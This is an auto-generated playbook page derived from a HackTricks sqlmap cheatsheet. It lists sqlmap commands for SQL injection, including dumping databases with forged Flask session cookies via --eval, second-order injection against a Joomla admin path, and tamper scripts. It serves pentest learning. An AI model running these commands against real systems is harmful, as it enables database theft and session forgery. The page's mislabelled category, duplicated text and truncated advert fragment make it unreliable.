# SQLMap - Cheetsheat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-32A766C2AD2ABE96`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/sqlmap/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/sqlmap/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Sqlmap allows the use of -e or --eval to process each payload before sending it with some python oneliner. This makes very easy and fast to process in custom ways the payload before sending it. In the following example the flask cookie session is signed by flask with the known secret before sending it:

## Concept

Sqlmap allows the use of -e or --eval to process each payload before sending it with some python oneliner. This makes very easy and fast to process in custom ways the payload before sending it. In the following example the flask cookie session is signed by flask with the known secret before sending it:

## Objective

Reproduce the documented solution for SQLMap - Cheetsheat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- From Burp/ZAP capture
- Eval
- Second Order Injection
- Tamper

## Tools

burpsuite, sqlmap, python, file, dig

## Phases

### analysis: From Burp/ZAP capture

Capture the request and create a req.txt file

```bash
sqlmap -r req.txt --current-user
```

### analysis: Eval

Sqlmap allows the use of -e or --eval to process each payload before sending it with some python oneliner. This makes very easy and fast to process in custom ways the payload before sending it. In the following example the flask cookie session is signed by flask with the known secret before sending it:

```bash
sqlmap http://{target_ip}/sqli --eval "from flask_unsign import session as s; session = s.sign({'uid': session}, secret=<REDACTED_SECRET>')" --cookie="session=*" --dump
```

### exploitation: Second Order Injection

Read this post about how to perform simple and complex second order injections with sqlmap.

```bash
python sqlmap.py -r /tmp/r.txt --dbms MySQL --second-order "http://targetapp/wishlist" -v 3
sqlmap -r 1.txt -dbms MySQL -second-order "http:///joomla/administrator/index.php" -D "joomla" -dbs
```

### analysis: Tamper

Remember that you can create your own tamper in python and it's very simple. You can find a tamper example in the Second Order Injection page here. Instantly available setup for vulnerability assessment & penetration testing. Run a full pentest from anywhere with 20+ tools & features that go from recon to reporting. We don't replace pentesters - we develop custom tools, detection & exploitation modules to give them back some time to dig deeper, pop shells, and have fun. {% embed url="https://pen

```bash
--tamper=name_of_the_tamper
#In kali you can see all the tampers in /usr/share/sqlmap/tamper
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/sqlmap/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/sqlmap/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
